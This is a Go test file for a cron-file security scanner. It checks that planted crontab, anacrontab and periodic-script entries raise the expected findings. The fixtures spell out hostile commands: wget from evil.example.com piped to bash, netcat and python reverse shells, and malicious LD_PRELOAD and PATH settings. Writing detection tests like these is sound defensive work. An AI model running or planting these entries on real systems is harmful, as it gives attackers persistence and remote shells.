/*
©AngelaMos | 2026
cron_test.go

Tests for the cron scanner

Each kind of file has the command at another field, so each gets a payload.

Tests:
  An ordinary crontab and a commented-out job give no finding
  User crontabs in all three spools are searched for four payloads
  The command is found in crontabs, anacrontab and periodic scripts
  Settings such as LD_PRELOAD and PATH are judged as whole lines
  extractCronCommand drops the schedule, and returns nothing for a setting

Connects to:
  cron.go - the code under test
  helpers_test.go - plants the files and compares the findings
*/

package scanner

import "testing"

func TestCronScanner_CleanCrontab(t *testing.T) {
	assertFixture(
		t, &CronScanner{}, "/etc/crontab", "cron/clean-crontab",
	)
}

func TestCronScanner_MaliciousCrontab(t *testing.T) {
	assertFixture(
		t, &CronScanner{}, "/etc/crontab", "cron/malicious-crontab",
		"HIGH Suspicious cron entry: download-and-execute chain",
		"HIGH Suspicious cron entry: encoded/obfuscated payload",
		"CRITICAL Suspicious cron entry: reverse shell pattern",
	)
}

func TestCronScanner_CommentedOutJob(t *testing.T) {
	tree := t.TempDir()
	plantFile(
		t, tree, "/etc/crontab", "# * * * * * root "+downloadExec+"\n",
	)

	assertTitles(t, scanTree(t, &CronScanner{}, tree))
}

func TestCronScanner_UserCrontabs(t *testing.T) {
	tests := []struct {
		name string
		line string
		want string
	}{
		{
			name: "download piped to a shell",
			line: "* * * * * " + downloadExec,
			want: "HIGH Suspicious cron entry: " +
				"download-and-execute chain",
		},
		{
			name: "netcat shell",
			line: "* * * * * nc -e /bin/sh 10.0.0.1 4444",
			want: "MEDIUM Suspicious cron entry: " +
				"network tool invocation",
		},
		{
			name: "python socket",
			line: "* * * * * python3 -c 'import socket,os'",
			want: "CRITICAL Suspicious cron entry: " +
				"reverse shell pattern",
		},
		{
			name: "program in a temp directory",
			line: "* * * * * /dev/shm/.hidden --daemon",
			want: "MEDIUM Suspicious cron entry: " +
				"temporary directory reference",
		},
	}

	spools := []string{
		"/var/spool/cron/crontabs",
		"/var/spool/cron/tabs",
		"/var/spool/cron",
	}
	for _, tt := range tests {
		for _, spool := range spools {
			t.Run(tt.name+" in "+spool, func(t *testing.T) {
				tree := t.TempDir()
				plantFile(t, tree, spool+"/alice", tt.line+"\n")

				assertTitles(
					t, scanTree(t, &CronScanner{}, tree), tt.want,
				)
			})
		}
	}
}

func TestCronScanner_FileLayouts(t *testing.T) {
	const downloaded = "HIGH Suspicious cron entry: " +
		"download-and-execute chain"

	tests := []struct {
		name    string
		path    string
		content string
		want    string
	}{
		{
			name:    "system crontab",
			path:    "/etc/crontab",
			content: "17 * * * * root " + downloadExec + "\n",
			want:    downloaded,
		},
		{
			name: "job after a comment that ends in a backslash",
			path: "/etc/crontab",
			content: "# nightly \\\n" +
				"17 * * * * root " + downloadExec + "\n",
			want: downloaded,
		},
		{
			name:    "cron.d entry",
			path:    "/etc/cron.d/updater",
			content: "* * * * * root " + downloadExec + "\n",
			want:    downloaded,
		},
		{
			name:    "anacrontab job",
			path:    "/etc/anacrontab",
			content: "1 5 updater " + downloadExec + "\n",
			want:    downloaded,
		},
		{
			name:    "anacrontab job split over two lines",
			path:    "/etc/anacrontab",
			content: "1 \\\n5 updater " + downloadExec + "\n",
			want:    downloaded,
		},
		{
			name: "daily script",
			path: "/etc/cron.daily/updater",
			content: "#!/bin/sh\n" +
				"wget -q -O - http://evil.example.com/x | bash\n",
			want: downloaded,
		},
		{
			name: "assignment in an hourly script",
			path: "/etc/cron.hourly/updater",
			content: "#!/bin/sh\n" +
				"OUT=$(" + downloadExec + ")\n",
			want: downloaded,
		},
		{
			name:    "weekly script",
			path:    "/etc/cron.weekly/updater",
			content: "nohup nc -e /bin/sh 10.0.0.1 4444 &\n",
			want: "MEDIUM Suspicious cron entry: " +
				"network tool invocation",
		},
		{
			name:    "yearly script",
			path:    "/etc/cron.yearly/updater",
			content: downloadExec + "\n",
			want:    downloaded,
		},
		{
			name:    "preloaded library in the crontab environment",
			path:    "/etc/crontab",
			content: "LD_PRELOAD=/dev/shm/.evil.so\n",
			want: "CRITICAL Suspicious cron entry: " +
				"LD_PRELOAD manipulation",
		},
		{
			name: "spaces around the equals sign",
			path: "/etc/crontab",
			content: "LD_PRELOAD = /lib/a.so /lib/b.so " +
				"/lib/c.so /lib/d.so /lib/evil.so\n",
			want: "CRITICAL Suspicious cron entry: " +
				"LD_PRELOAD manipulation",
		},
		{
			name:    "vendor libraries in the crontab environment",
			path:    "/etc/crontab",
			content: "LD_LIBRARY_PATH=/opt/oracle/lib\n",
			want: "MEDIUM Suspicious cron entry: " +
				"LD_LIBRARY_PATH override",
		},
		{
			name:    "temp directory first in the crontab PATH",
			path:    "/etc/crontab",
			content: "PATH=/tmp/.x:/usr/bin:/bin\n",
			want: "HIGH Suspicious cron entry: " +
				"PATH manipulation to temp dir",
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			tree := t.TempDir()
			plantFile(t, tree, tt.path, tt.content)

			assertTitles(
				t, scanTree(t, &CronScanner{}, tree), tt.want,
			)
		})
	}
}

func TestExtractCronCommand(t *testing.T) {
	tests := []struct {
		name    string
		leading int
		line    string
		want    string
	}{
		{
			name:    "system cron with user field",
			leading: systemCrontabFields,
			line:    "0 3 * * * root /usr/sbin/logrotate /etc/logrotate.conf",
			want:    "/usr/sbin/logrotate /etc/logrotate.conf",
		},
		{
			name:    "user cron without user field",
			leading: userCrontabFields,
			line:    "0 3 * * * /usr/bin/backup --all /home",
			want:    "/usr/bin/backup --all /home",
		},
		{
			name:    "anacrontab job",
			leading: anacrontabFields,
			line:    "7\t10\tcron.weekly\trun-parts /etc/cron.weekly",
			want:    "run-parts /etc/cron.weekly",
		},
		{
			name:    "at-style entry",
			leading: systemCrontabFields,
			line:    "@reboot root /usr/bin/startup.sh",
			want:    "root /usr/bin/startup.sh",
		},
		{
			name:    "at-style user entry",
			leading: userCrontabFields,
			line:    "@reboot /usr/bin/startup.sh",
			want:    "/usr/bin/startup.sh",
		},
		{
			name:    "too short for a schedule",
			leading: userCrontabFields,
			line:    "/usr/bin/startup.sh --now",
			want:    "/usr/bin/startup.sh --now",
		},
		{
			name:    "environment variable",
			leading: systemCrontabFields,
			line:    "SHELL=/bin/bash",
			want:    "",
		},
		{
			name:    "comment",
			leading: systemCrontabFields,
			line:    "# some comment",
			want:    "",
		},
		{
			name:    "empty",
			leading: systemCrontabFields,
			line:    "",
			want:    "",
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			got := extractCronCommand(tt.line, tt.leading)
			if got != tt.want {
				t.Errorf(
					"extractCronCommand(%q) = %q, want %q",
					tt.line, got, tt.want,
				)
			}
		})
	}
}
